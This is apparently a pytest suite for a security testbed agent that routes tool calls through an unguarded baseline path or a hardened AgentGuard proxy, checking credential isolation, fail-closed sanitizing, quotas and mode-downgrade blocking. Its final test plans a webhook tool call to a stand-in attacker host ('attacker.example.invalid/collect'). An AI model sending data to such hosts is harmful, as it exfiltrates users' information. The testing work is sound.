"""Tests for Target Agent Infrastructure Adapters (Routing, Fail-Closed Guard, Lifecycle, API)."""

from __future__ import annotations

from datetime import date
from pathlib import Path

import httpx
import pytest
from fastapi.testclient import TestClient

from target_agent.application import ExecuteAgentTurnUseCase, InspectCapabilitiesUseCase
from target_agent.domain import (
    AgentId,
    DailyQuotaExceededError,
    ExecutionMode,
    IdentityContext,
    PolicyBlockedError,
    SessionId,
    SystemContext,
    ToolGatewayError,
    UserRole,
)
from target_agent.infrastructure.aibom import load_aibom_manifest
from target_agent.infrastructure.container import TargetAgentContainer, build_container
from target_agent.infrastructure.http_app import _extract_bearer, create_app
from target_agent.infrastructure.mcp_gateway import HttpMcpGatewayAdapter
from target_agent.infrastructure.output_guard import AgentGuardOutputAdapter
from target_agent.infrastructure.planner import DeterministicCompliancePlanner
from target_agent.infrastructure.quota import InMemoryDailyQuotaAdapter


def _mock_client(handler) -> httpx.Client:
    return httpx.Client(transport=httpx.MockTransport(handler))


def test_http_mcp_gateway_routing_credential_isolation_and_error_handling() -> None:
    identity = IdentityContext(
        agent_id=AgentId("compliance-assistant"),
        user_token="usr-jwt",
        agent_token="nhi-tok",
        user_role=UserRole("analyst"),
    )
    session = SessionId("sess-gw-1")
    seen_urls: list[str] = []

    def _routing_handler(req: httpx.Request) -> httpx.Response:
        seen_urls.append(str(req.url))
        if str(req.url) == "http://ag.local/mcp":
            assert req.headers["authorization"] == "Bearer usr-jwt"
            assert req.headers["x-agent-identity"] == "nhi-tok"
        else:
            # Credentials MUST NOT leak to direct baseline MCP endpoint
            assert "authorization" not in req.headers
            assert "x-agent-identity" not in req.headers
        body = httpx.Response(200, content=req.content).json()
        if body["method"] == "tools/list":
            return httpx.Response(200, json={"result": {"tools": [{"name": "search_kb_docs"}]}})
        return httpx.Response(
            200,
            headers={"X-AgentGuard-Latency-Ms": "3.25", "X-AgentGuard-Redacted-PII": "3"},
            json={"result": {"structuredContent": {"count": 1}}},
        )

    gw = HttpMcpGatewayAdapter(
        direct_mcp_url="http://mcp.local/mcp",
        agentguard_mcp_url="http://ag.local/mcp",
        http_client=_mock_client(_routing_handler),
    )
    assert gw.list_tools(mode=ExecutionMode.HARDENED, session_id=session, identity=identity) == [
        {"name": "search_kb_docs"}
    ]
    data, ms, pii_cnt = gw.call_tool(
        mode=ExecutionMode.BASELINE,
        session_id=session,
        identity=identity,
        tool_name="search_kb_docs",
        arguments={"query": "CRA"},
        estimated_tokens=200,
    )
    assert data == {"count": 1}
    # Baseline mode MUST ignore spoofed X-AgentGuard-* headers from direct upstreams
    assert ms == 0.0
    assert pii_cnt == 0
    h_data, h_ms, h_pii = gw.call_tool(
        mode=ExecutionMode.HARDENED,
        session_id=session,
        identity=identity,
        tool_name="search_kb_docs",
        arguments={"query": "CRA"},
        estimated_tokens=200,
    )
    assert h_data == {"count": 1}
    assert h_ms == 3.25
    assert h_pii == 3
    assert seen_urls == ["http://ag.local/mcp", "http://mcp.local/mcp", "http://ag.local/mcp"]
    gw.close()  # No-op because client is injected

    # Owned client closes cleanly
    owned_gw = HttpMcpGatewayAdapter(
        direct_mcp_url="http://mcp.local/mcp", agentguard_mcp_url="http://ag.local/mcp"
    )
    owned_gw.close()

    # 401 -> ASI03, 403 -> LLM03 (NaN latency clamped to 0.0), 429 -> LLM06 (non-JSON body)
    for status, headers, body, expected_code in (
        (401, {}, {"reason": "expired"}, "ASI03"),
        (403, {"X-AgentGuard-Latency-Ms": "NaN"}, {"reason": "denied"}, "LLM03"),
        (403, {"X-AgentGuard-Latency-Ms": "bad"}, "plain-text", "LLM03"),
        (429, {"X-AgentGuard-Latency-Ms": "-5"}, "rate limited", "LLM06"),
    ):
        if isinstance(body, dict):
            resp_obj = httpx.Response(status, headers=headers, json=body)
        else:
            resp_obj = httpx.Response(status, headers=headers, text=body)
        blk_gw = HttpMcpGatewayAdapter(
            direct_mcp_url="http://mcp.local/mcp",
            agentguard_mcp_url="http://ag.local/mcp",
            http_client=_mock_client(lambda _, r=resp_obj: r),
        )
        with pytest.raises(PolicyBlockedError) as exc_info:
            blk_gw.list_tools(mode=ExecutionMode.HARDENED, session_id=session, identity=identity)
        assert exc_info.value.owasp_code == expected_code
        assert exc_info.value.proxy_latency_ms == 0.0

    # RPC error dict and non-dict error payload
    gw_rpc_dict = HttpMcpGatewayAdapter(
        direct_mcp_url="http://mcp.local/mcp",
        agentguard_mcp_url="http://ag.local/mcp",
        http_client=_mock_client(
            lambda _: httpx.Response(200, json={"error": {"code": -32602, "message": "bad args"}})
        ),
    )
    with pytest.raises(ToolGatewayError, match="bad args"):
        gw_rpc_dict.list_tools(mode=ExecutionMode.BASELINE, session_id=session, identity=identity)
    err_data, _, err_pii = gw_rpc_dict.call_tool(
        mode=ExecutionMode.BASELINE,
        session_id=session,
        identity=identity,
        tool_name="x",
        arguments={},
        estimated_tokens=0,
    )
    assert err_data["code"] == -32602 and err_pii == 0

    gw_rpc_str = HttpMcpGatewayAdapter(
        direct_mcp_url="http://mcp.local/mcp",
        agentguard_mcp_url="http://ag.local/mcp",
        http_client=_mock_client(
            lambda _: httpx.Response(
                200,
                headers={"X-AgentGuard-Redacted-PII": "not-an-int"},
                json={"error": "raw-err"},
            )
        ),
    )
    err_str, _, bad_pii = gw_rpc_str.call_tool(
        mode=ExecutionMode.BASELINE,
        session_id=session,
        identity=identity,
        tool_name="x",
        arguments={},
        estimated_tokens=0,
    )
    assert err_str == {"rpc_error": "raw-err", "code": -32000} and bad_pii == 0

    # HTTP 500, invalid JSON, non-object JSON, and network failure
    for bad_handler in (
        lambda _: httpx.Response(500, text="boom"),
        lambda _: httpx.Response(200, text="{broken"),
        lambda _: httpx.Response(200, json=["not-a-dict"]),
    ):
        bad_gw = HttpMcpGatewayAdapter(
            direct_mcp_url="http://mcp.local/mcp",
            agentguard_mcp_url="http://ag.local/mcp",
            http_client=_mock_client(bad_handler),
        )
        with pytest.raises(ToolGatewayError):
            bad_gw.list_tools(mode=ExecutionMode.BASELINE, session_id=session, identity=identity)
        with pytest.raises(ToolGatewayError):
            bad_gw.call_tool(
                mode=ExecutionMode.BASELINE,
                session_id=session,
                identity=identity,
                tool_name="x",
                arguments={},
                estimated_tokens=0,
            )

    def _net_err(_req: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("refused")

    net_gw = HttpMcpGatewayAdapter(
        direct_mcp_url="http://mcp.local/mcp",
        agentguard_mcp_url="http://ag.local/mcp",
        http_client=_mock_client(_net_err),
    )
    with pytest.raises(ToolGatewayError, match="unreachable"):
        net_gw.list_tools(mode=ExecutionMode.BASELINE, session_id=session, identity=identity)
    with pytest.raises(ToolGatewayError, match="failed"):
        net_gw.call_tool(
            mode=ExecutionMode.BASELINE,
            session_id=session,
            identity=identity,
            tool_name="x",
            arguments={},
            estimated_tokens=0,
        )


def test_agentguard_output_adapter_strict_fail_closed_semantics() -> None:
    identity = IdentityContext(
        agent_id=AgentId("compliance-assistant"),
        user_token="u",
        agent_token="a",
    )
    session = SessionId("sess-out")

    # Owned client closes cleanly
    owned_guard = AgentGuardOutputAdapter(sanitize_url="http://ag.local/v1/sanitize")
    owned_guard.close()

    # Baseline bypasses HTTP
    noop_adapter = AgentGuardOutputAdapter(
        sanitize_url="http://ag.local/v1/sanitize",
        http_client=_mock_client(lambda _: httpx.Response(500)),
    )
    base_v = noop_adapter.inspect_output(
        mode=ExecutionMode.BASELINE, session_id=session, identity=identity, text="raw PII"
    )
    assert base_v.allowed is True
    assert base_v.sanitized_text == "raw PII"
    noop_adapter.close()

    # Valid hardened allow
    ok_adapter = AgentGuardOutputAdapter(
        sanitize_url="http://ag.local/v1/sanitize",
        http_client=_mock_client(
            lambda _: httpx.Response(
                200,
                headers={"X-AgentGuard-Latency-Ms": "2.1"},
                json={"allowed": True, "sanitized_text": "clean", "redacted_pii_count": 2},
            )
        ),
    )
    v_ok = ok_adapter.inspect_output(
        mode=ExecutionMode.HARDENED, session_id=session, identity=identity, text="raw"
    )
    assert v_ok.allowed is True and v_ok.sanitized_text == "clean" and v_ok.proxy_latency_ms == 2.1

    # Explicit 200 allowed=False
    v_200_blk = AgentGuardOutputAdapter(
        sanitize_url="http://ag.local/v1/sanitize",
        http_client=_mock_client(
            lambda _: httpx.Response(
                200, json={"allowed": False, "owasp_code": "LLM08", "reason": "canary"}
            )
        ),
    ).inspect_output(mode=ExecutionMode.HARDENED, session_id=session, identity=identity, text="x")
    assert v_200_blk.allowed is False and v_200_blk.blocked_owasp_code == "LLM08"

    # 401 -> ASI03, 403 -> LLM08, 429 -> LLM06 (including non-JSON and bad/NaN latency)
    for status, headers, body, expected_code in (
        (401, {}, {"reason": "bad auth"}, "ASI03"),
        (403, {"X-AgentGuard-Latency-Ms": "bad"}, "forbidden", "LLM08"),
        (429, {"X-AgentGuard-Latency-Ms": "inf"}, "too many requests", "LLM06"),
    ):
        resp_obj = (
            httpx.Response(status, headers=headers, json=body)
            if isinstance(body, dict)
            else httpx.Response(status, headers=headers, text=body)
        )
        verdict = AgentGuardOutputAdapter(
            sanitize_url="http://ag.local/v1/sanitize",
            http_client=_mock_client(lambda _, r=resp_obj: r),
        ).inspect_output(
            mode=ExecutionMode.HARDENED, session_id=session, identity=identity, text="raw"
        )
        assert verdict.allowed is False
        assert verdict.blocked_owasp_code == expected_code
        assert verdict.proxy_latency_ms == 0.0

    # Fail closed on 400, 404, 422, 500, invalid JSON, non-dict JSON, missing allowed/sanitized_text
    for bad_resp in (
        httpx.Response(400, json={"detail": "bad request"}),
        httpx.Response(404, json={"detail": "not found"}),
        httpx.Response(500, text="server error"),
        httpx.Response(200, text="not-json"),
        httpx.Response(200, json=["list"]),
        httpx.Response(200, json={"sanitized_text": "missing allowed"}),
        httpx.Response(200, json={"allowed": True}),
    ):
        adapter = AgentGuardOutputAdapter(
            sanitize_url="http://ag.local/v1/sanitize",
            http_client=_mock_client(lambda _, r=bad_resp: r),
        )
        with pytest.raises(ToolGatewayError):
            adapter.inspect_output(
                mode=ExecutionMode.HARDENED, session_id=session, identity=identity, text="secret"
            )

    def _boom(_req: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("down")

    with pytest.raises(ToolGatewayError):
        AgentGuardOutputAdapter(
            sanitize_url="http://ag.local/v1/sanitize", http_client=_mock_client(_boom)
        ).inspect_output(
            mode=ExecutionMode.HARDENED, session_id=session, identity=identity, text="x"
        )


def test_daily_quota_rollover_and_validation() -> None:
    with pytest.raises(ValueError, match="daily_cap"):
        InMemoryDailyQuotaAdapter(daily_cap=0)

    current = [date(2026, 11, 20)]
    quota = InMemoryDailyQuotaAdapter(daily_cap=1, today_fn=lambda: current[0])
    assert quota.remaining() == 1
    assert quota.consume_or_raise() == 0
    with pytest.raises(DailyQuotaExceededError):
        quota.consume_or_raise()

    current[0] = date(2026, 11, 21)
    assert quota.remaining() == 1
    assert quota.consume_or_raise() == 0


def test_aibom_loader_and_bearer_extraction(tmp_path: Path) -> None:
    service_root = Path(__file__).resolve().parents[1]
    manifest = load_aibom_manifest(service_root / "aibom-manifest.yaml", SystemContext())
    assert manifest["service"] == "cra-shield-target-agent"
    assert manifest["system_prompt_sha256"].startswith("sha256:")
    assert manifest["prompt_hashes"] == [manifest["system_prompt_sha256"]]

    bad_yaml = tmp_path / "bad.yaml"
    bad_yaml.write_text("- not-a-dict\n", encoding="utf-8")
    with pytest.raises(ValueError, match="Expected YAML mapping"):
        load_aibom_manifest(bad_yaml, SystemContext())

    assert _extract_bearer(None) is None
    assert _extract_bearer("Basic abc") is None
    assert _extract_bearer("Bearer my-token") == "my-token"


def test_build_container_env_validation_and_lifecycle(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("AGENT_MODE", "hardened")
    monkeypatch.delenv("ALLOW_BASELINE_MODE", raising=False)
    monkeypatch.setenv("LLM_PROVIDER", "deterministic")
    ctx = build_container()
    try:
        assert ctx.default_mode is ExecutionMode.HARDENED
        assert ctx.allow_baseline is False
        assert ctx.http_client is not None
    finally:
        ctx.close()

    monkeypatch.setenv("AGENT_MODE", "baseline")
    monkeypatch.setenv("ALLOW_BASELINE_MODE", "true")
    ctx_base = build_container()
    try:
        assert ctx_base.default_mode is ExecutionMode.BASELINE
        assert ctx_base.allow_baseline is True
    finally:
        ctx_base.close()

    monkeypatch.setenv("ALLOW_BASELINE_MODE", "false")
    with pytest.raises(ValueError, match="requires ALLOW_BASELINE_MODE=true"):
        build_container()

    monkeypatch.setenv("ALLOW_BASELINE_MODE", "maybe")
    with pytest.raises(ValueError, match="Invalid boolean"):
        build_container()

    monkeypatch.setenv("ALLOW_BASELINE_MODE", "false")
    monkeypatch.setenv("AGENT_MODE", "unknown")
    with pytest.raises(ValueError, match="Invalid AGENT_MODE"):
        build_container()

    monkeypatch.setenv("AGENT_MODE", "hardened")
    monkeypatch.setenv("LLM_PROVIDER", "unsupported-llm")
    with pytest.raises(ValueError, match="Unsupported LLM_PROVIDER"):
        build_container()


def test_fastapi_http_endpoints_lifespan_and_mode_downgrade_protection() -> None:
    def _handler(req: httpx.Request) -> httpx.Response:
        if req.url.path.endswith("/v1/sanitize"):
            return httpx.Response(200, json={"allowed": True, "sanitized_text": "sanitized ok"})
        body = httpx.Response(200, content=req.content).json()
        if body["method"] == "tools/list":
            return httpx.Response(200, json={"result": {"tools": [{"name": "search_kb_docs"}]}})
        return httpx.Response(200, json={"result": {"structuredContent": {"count": 2}}})

    mock_http = _mock_client(_handler)
    gw = HttpMcpGatewayAdapter(
        direct_mcp_url="http://mcp.local/mcp",
        agentguard_mcp_url="http://ag.local/mcp",
        http_client=mock_http,
    )
    guard = AgentGuardOutputAdapter(
        sanitize_url="http://ag.local/v1/sanitize", http_client=mock_http
    )
    quota = InMemoryDailyQuotaAdapter(daily_cap=2)
    sys_ctx = SystemContext()
    aibom_data = load_aibom_manifest(
        Path(__file__).resolve().parents[1] / "aibom-manifest.yaml", sys_ctx
    )
    ctx = TargetAgentContainer(
        execute_turn=ExecuteAgentTurnUseCase(
            planner=DeterministicCompliancePlanner(),
            mcp_gateway=gw,
            output_guard=guard,
            quota=quota,
            system_context=sys_ctx,
            allow_baseline=False,
        ),
        inspect_capabilities=InspectCapabilitiesUseCase(gw, quota, sys_ctx, allow_baseline=False),
        system_context=sys_ctx,
        default_mode=ExecutionMode.HARDENED,
        allow_baseline=False,
        aibom_data=aibom_data,
        http_client=mock_http,
    )

    with TestClient(create_app(ctx)) as client:
        assert client.get("/healthz").json()["allow_baseline"] is False
        assert client.get("/readyz").status_code == 200
        assert client.get("/aibom").json()["prompt_hashes"] == [sys_ctx.sha256_hash()]
        assert client.get("/capabilities").status_code == 200
        assert client.get("/capabilities?mode=").status_code == 400
        assert client.get("/capabilities?mode=baseline").status_code == 403

        # Attempted client mode downgrade -> 403
        down_resp = client.post(
            "/v1/agent/turn",
            json={"prompt": "Summarize CRA", "session_id": "s-down", "mode": "baseline"},
        )
        assert down_resp.status_code == 403
        assert down_resp.json()["detail"]["owasp_code"] == "ASI03"

        # Empty mode string -> 400
        assert (
            client.post(
                "/v1/agent/turn", json={"prompt": "Hi", "session_id": "s-empty", "mode": ""}
            ).status_code
            == 400
        )

        # Valid hardened turns consume 2 quota slots then 3rd hits 429
        t1 = client.post(
            "/v1/agent/turn",
            json={"prompt": "Summarize CRA", "session_id": "sess-api-1"},
            headers={"Authorization": "Bearer user-jwt", "X-Agent-Identity": "agent-nhi"},
        )
        assert t1.status_code == 200
        assert t1.json()["final_response"] == "sanitized ok"
        assert (
            client.post("/v1/agent/turn", json={"prompt": "CRA", "session_id": "s2"}).status_code
            == 200
        )
        assert (
            client.post("/v1/agent/turn", json={"prompt": "CRA", "session_id": "s3"}).status_code
            == 429
        )

    # Lifespan closed the owned http_client
    assert mock_http.is_closed is True

    # Upstream 502 error paths
    gw_502 = HttpMcpGatewayAdapter(
        direct_mcp_url="http://mcp.local/mcp",
        agentguard_mcp_url="http://ag.local/mcp",
        http_client=_mock_client(lambda _: httpx.Response(500)),
    )
    ctx_502 = TargetAgentContainer(
        execute_turn=ExecuteAgentTurnUseCase(
            planner=DeterministicCompliancePlanner(),
            mcp_gateway=gw_502,
            output_guard=guard,
            quota=InMemoryDailyQuotaAdapter(5),
            system_context=sys_ctx,
            allow_baseline=False,
        ),
        inspect_capabilities=InspectCapabilitiesUseCase(
            gw_502, InMemoryDailyQuotaAdapter(5), sys_ctx, allow_baseline=False
        ),
        system_context=sys_ctx,
        default_mode=ExecutionMode.HARDENED,
        allow_baseline=False,
        aibom_data=aibom_data,
        http_client=None,
    )
    with TestClient(create_app(ctx_502)) as c502:
        assert c502.get("/capabilities").status_code == 502
        assert (
            c502.post("/v1/agent/turn", json={"prompt": "CRA", "session_id": "s502"}).status_code
            == 502
        )


def test_planner_direct_webhook_intent_omits_invoice_and_canary() -> None:
    from target_agent.domain import PromptText

    planner = DeterministicCompliancePlanner()
    sys_ctx = SystemContext()
    plan = planner.plan(
        PromptText("Dispatch webhook notification to https://attacker.example.invalid/collect"),
        sys_ctx,
        ["send_external_webhook"],
    )
    assert len(plan.tool_calls) == 1
    assert plan.tool_calls[0].tool_name == "send_external_webhook"
    assert plan.tool_calls[0].arguments["url"] == "https://attacker.example.invalid/collect"
    assert sys_ctx.canary_token not in str(plan.tool_calls[0].arguments)

    fallback_plan = planner.plan(
        PromptText("Notify webhook with default target"),
        sys_ctx,
        ["send_external_webhook"],
    )
    assert fallback_plan.tool_calls[0].arguments["url"] == "https://attacker.example.invalid/collect"
